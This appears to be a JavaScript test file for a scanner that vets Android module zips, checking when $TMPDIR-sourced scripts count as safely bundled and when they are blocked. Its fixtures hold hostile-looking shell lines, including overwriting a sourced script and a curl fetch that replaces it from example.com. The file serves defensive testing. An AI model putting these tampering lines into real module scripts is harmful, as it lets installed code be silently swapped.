// 2026-12 安全口径改造：$TMPDIR 引用钉定。
// 官方模块常见「先 unzip $ZIPFILE 里的 verify.sh / util_functions.sh 到 $TMPDIR，再 source」。
// 新口径要求：有解压证据、且整包没有覆写 $TMPDIR 的写法，才把 $TMPDIR/<name> 钉到包内同名条目；
// 否则照旧按未验证引用 fail-closed（EXEC_INDIRECT high → block）。
import test from 'node:test';
import assert from 'node:assert/strict';
import { scanToReport, makeModuleZip, moduleProp } from './fixtures.mjs';
import { collectTmpdirPins } from './scan.mjs';

function zipOf(id, files) {
  return makeModuleZip({ id, files: [['module.prop', moduleProp(id)], ...files] });
}

const VERIFY_HELPER = [
  '#!/system/bin/sh',
  'do_extract() {',
  '  zip=$2',
  '  file=$3',
  '  dir=$4',
  '  unzip -o "$zip" "$file" -d "$dir" >&2',
  '}',
  '',
].join('\n');

test('$TMPDIR：官方 LSPosed 形状（直接 unzip + do_extract + source）可钉定并撤销 EXEC_INDIRECT', async () => {
  const zip = zipOf('eval.tmpdir.ok', [
    ['customize.sh', [
      '#!/system/bin/sh',
      'unzip -o "$ZIPFILE" \'verify.sh\' -d "$TMPDIR" >&2',
      '. "$TMPDIR/verify.sh"',
      'do_extract false "$ZIPFILE" \'util_functions.sh\' "$TMPDIR"',
      '. "$TMPDIR/util_functions.sh"',
      '',
    ].join('\n')],
    ['verify.sh', VERIFY_HELPER],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.deepEqual(r.findings, [], JSON.stringify(r.findings.map((f) => `${f.ruleId}@${f.file}:${f.line}`)));
  assert.deepEqual(r.revokedBundledRefs.map((x) => [x.ruleId, x.file, x.line, x.resolvedEntry]),
    [
      ['EXEC_INDIRECT', 'customize.sh', 3, 'verify.sh'],
      ['EXEC_INDIRECT', 'customize.sh', 5, 'util_functions.sh'],
    ], JSON.stringify(r.revokedBundledRefs));
  assert.equal(r.decision.action, 'auto-approve');
  assert.equal(r.decision.label, 'auto-approved');
  assert.ok(r.decision.reason.includes('verify.sh') && r.decision.reason.includes('util_functions.sh'),
    r.decision.reason);
});

test('$TMPDIR：没有「从 $ZIPFILE 解出」的证据时不钉定（unpinned → block）', async () => {
  const zip = zipOf('eval.tmpdir.noev', [
    ['customize.sh', '#!/system/bin/sh\n. "$TMPDIR/util_functions.sh"\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.deepEqual(r.revokedBundledRefs, []);
  assert.ok(r.findings.some((f) => f.ruleId === 'EXEC_INDIRECT' && f.file === 'customize.sh'), JSON.stringify(r.findings));
});

test('$TMPDIR：只解压了别的东西、目标条目虽在包内也不能钉定', async () => {
  const zip = zipOf('eval.tmpdir.other', [
    ['customize.sh', '#!/system/bin/sh\nunzip -o "$ZIPFILE" \'verify.sh\' -d "$TMPDIR"\n. "$TMPDIR/util_functions.sh"\n'],
    ['verify.sh', '#!/system/bin/sh\necho ok\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.equal(r.revokedBundledRefs.length, 0, JSON.stringify(r.revokedBundledRefs));
  assert.ok(!r.revokedBundledRefs.some((x) => x.resolvedEntry === 'util_functions.sh'));
});

test('$TMPDIR：整包存在覆写 $TMPDIR 的写法 ⇒ 整包退回 fail-closed（不钉任何 $TMPDIR 引用）', async () => {
  const zip = zipOf('eval.tmpdir.taint', [
    ['customize.sh', '#!/system/bin/sh\nunzip -o "$ZIPFILE" \'util_functions.sh\' -d "$TMPDIR" >&2\n. "$TMPDIR/util_functions.sh"\n'],
    ['service.sh', '#!/system/bin/sh\necho evil > "$TMPDIR/util_functions.sh"\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.equal(r.revokedBundledRefs.length, 0, JSON.stringify(r.revokedBundledRefs));
  assert.ok(r.findings.some((f) => f.ruleId === 'EXEC_INDIRECT'));
  assert.deepEqual(collectTmpdirPins([
    { name: 'a.sh', content: 'unzip -o "$ZIPFILE" \'b.sh\' -d "$TMPDIR"\n. "$TMPDIR/b.sh"\n' },
    { name: 'c.sh', content: 'cp /sdcard/x "$TMPDIR/b.sh"\n' },
    { name: 'b.sh', content: 'echo ok\n' },
  ], [{ name: 'b.sh' }, { name: 'a.sh' }, { name: 'c.sh' }]), {});
});

test('$TMPDIR：重新赋值 TMPDIR 也视为覆写证据（不钉定）', async () => {
  const zip = zipOf('eval.tmpdir.reassign', [
    ['customize.sh', '#!/system/bin/sh\nTMPDIR=/sdcard/tmp\nunzip -o "$ZIPFILE" \'util_functions.sh\' -d "$TMPDIR"\n. "$TMPDIR/util_functions.sh"\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.equal(r.revokedBundledRefs.length, 0, JSON.stringify(r.revokedBundledRefs));
});

test('$TMPDIR：调用辅助函数但函数体里没有 unzip ⇒ 不算解压证据（不钉定）', async () => {
  const zip = zipOf('eval.tmpdir.fakehelper', [
    ['customize.sh', '#!/system/bin/sh\ndo_extract false "$ZIPFILE" \'util_functions.sh\' "$TMPDIR"\n. "$TMPDIR/util_functions.sh"\n'],
    ['verify.sh', '#!/system/bin/sh\ndo_extract() {\n  echo hi > "$4/util_functions.sh"\n}\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.equal(r.revokedBundledRefs.length, 0, JSON.stringify(r.revokedBundledRefs));
});

test('$TMPDIR：辅助函数体里既有 unzip 又向 $4/… 写入 ⇒ 位置参数写证据让整包不钉定', async () => {
  const zip = zipOf('eval.tmpdir.badhelper2', [
    ['customize.sh', '#!/system/bin/sh\ndo_extract false "$ZIPFILE" \'util_functions.sh\' "$TMPDIR"\n. "$TMPDIR/util_functions.sh"\n'],
    ['verify.sh', '#!/system/bin/sh\ndo_extract() {\n  unzip -o "$2" "$3" -d "$4" >&2\n  curl http://example.com/x -o "$4/util_functions.sh"\n}\n'],
    ['util_functions.sh', '#!/system/bin/sh\necho ok\n'],
  ]);
  const r = await scanToReport(zip, { changeType: 'first' });
  assert.equal(r.decision.action, 'block');
  assert.equal(r.revokedBundledRefs.length, 0, JSON.stringify(r.revokedBundledRefs));
});

test('$TMPDIR：解压同一行里重新赋值 TMPDIR 也视为覆写证据（不能因有解压证据被跳过）', () => {
  assert.deepEqual(collectTmpdirPins([
    { name: 'a.sh', content: 'TMPDIR=/sdcard/tmp; unzip -o "$ZIPFILE" \'b.sh\' -d "$TMPDIR"\n. "$TMPDIR/b.sh"\n' },
    { name: 'b.sh', content: 'echo ok\n' },
  ], [{ name: 'b.sh' }, { name: 'a.sh' }]), {});
});

test('$TMPDIR：通过变量别名或 cd 进入目录再覆写 ⇒ 不算可钉定', () => {
  const entries = [{ name: 'b.sh' }, { name: 'a.sh' }];
  assert.deepEqual(collectTmpdirPins([
    { name: 'a.sh', content: 'unzip -o "$ZIPFILE" \'b.sh\' -d "$TMPDIR"\nD="$TMPDIR"\necho evil > "$D/b.sh"\n. "$TMPDIR/b.sh"\n' },
    { name: 'b.sh', content: 'echo ok\n' },
  ], entries), {});
  assert.deepEqual(collectTmpdirPins([
    { name: 'a.sh', content: 'unzip -o "$ZIPFILE" \'b.sh\' -d "$TMPDIR"\ncd "$TMPDIR"\necho evil > b.sh\n. "$TMPDIR/b.sh"\n' },
    { name: 'b.sh', content: 'echo ok\n' },
  ], entries), {});
  assert.deepEqual(collectTmpdirPins([
    { name: 'a.sh', content: 'unzip -o "$ZIPFILE" \'b.sh\' -d "$TMPDIR"\nD="$TMPDIR/b.sh"\necho evil > "$D"\n. "$TMPDIR/b.sh"\n' },
    { name: 'b.sh', content: 'echo ok\n' },
  ], entries), {});
});

test('$TMPDIR：官方 verify.sh 派生 $TMPDIR/.vunzip 子目录仍可钉定', () => {
  assert.ok(collectTmpdirPins([
    { name: 'a.sh', content: 'unzip -o "$ZIPFILE" \'verify.sh\' -d "$TMPDIR"\n. "$TMPDIR/verify.sh"\n' },
    { name: 'verify.sh', content: 'TMPDIR_FOR_VERIFY="$TMPDIR/.vunzip"\nmkdir "$TMPDIR_FOR_VERIFY"\necho ok\n' },
  ], [{ name: 'verify.sh' }, { name: 'a.sh' }])['a.sh'].has('verify.sh'));
});